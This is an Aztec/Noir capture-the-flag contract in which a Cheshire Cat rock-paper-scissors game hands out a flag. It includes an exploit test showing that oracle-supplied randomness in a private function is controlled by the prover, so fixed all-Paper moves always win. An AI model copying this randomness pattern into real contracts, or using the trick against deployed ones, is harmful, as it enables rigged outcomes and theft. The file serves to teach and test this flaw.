use aztec::macros::aztec;

#[aztec]
pub contract LuckyGuess {
    use aztec::{
        macros::{functions::{external, initializer}, storage::storage},
        oracle::random::random,
        protocol::address::AztecAddress,
        state_vars::PublicImmutable,
    };
    use flag_emitter::FlagEmitter;

    #[storage]
    struct Storage<Context> {
        flag_emitter: PublicImmutable<AztecAddress, Context>,
    }

    #[external("public")]
    #[initializer]
    fn constructor(flag_emitter: AztecAddress) {
        self.storage.flag_emitter.initialize(flag_emitter);
    }

    /// The Cheshire Cat challenges you to Wonderland Roshambo.
    /// Five rounds. Five chances. Only the luckiest may pass.
    ///
    ///   0 = Rock
    ///   1 = Paper
    ///   2 = Scissors
    ///
    /// "We're all mad here," grins the Cat.
    #[external("private")]
    fn capture_flag(moves: [u8; 5]) {
        for i in 0..5 {
            assert(moves[i] < 3, "Only three choices exist beyond the looking glass");

            // Safety: the Cheshire Cat draws fate from the looking glass
            let fate = unsafe { random() };
            let fate_bytes: [u8; 32] = fate.to_le_bytes();
            let cat_move: u8 = fate_bytes[0] % 3;

            let result: u8 = (moves[i] + 3 - cat_move) % 3;
            assert(result == 1, "The Cheshire Cat grins and fades away");
        }

        let solver = self.msg_sender();
        self.enqueue(FlagEmitter::at(self.storage.flag_emitter.read()).emit_flag(solver));
    }

    // ------- EXPLOIT TEST -------
    // Vulnerability: random() in private functions calls an oracle the PROVER controls.
    // By patching TXE to return Fr(0) for getRandomField, cat_move = 0 % 3 = 0 (Rock).
    // moves = [1,1,1,1,1] (all Paper) wins: (1 + 3 - 0) % 3 = 1
    mod test {
        use crate::LuckyGuess;
        use aztec::{
            protocol::address::AztecAddress,
            test::helpers::test_environment::TestEnvironment,
        };

        #[test]
        unconstrained fn test_exploit_random_is_prover_controlled() {
            let mut env = TestEnvironment::new();
            let solver = env.create_light_account();

            // Deploy FlagEmitter - path format: "relative/path/ContractClassName"
            // TXE looks for: <path>/target/<pkg>-<ContractClassName>.json
            let flag_emitter_address =
                env.deploy("../../flag_emitter/FlagEmitter").without_initializer();

            // Deploy LuckyGuess - local contract: just the class name
            let lucky_guess_address = env
                .deploy("LuckyGuess")
                .with_public_initializer(
                    solver,
                    LuckyGuess::interface().constructor(flag_emitter_address),
                );

            // With TXE patched: random() returns Fr(0) so cat_move = 0 (Rock)
            // Paper (1) always beats Rock: (1+3-0)%3 = 1
            env.call_private(
                solver,
                LuckyGuess::at(lucky_guess_address).capture_flag([1, 1, 1, 1, 1]),
            );
        }
    }
    // ------- END EXPLOIT TEST -------
}
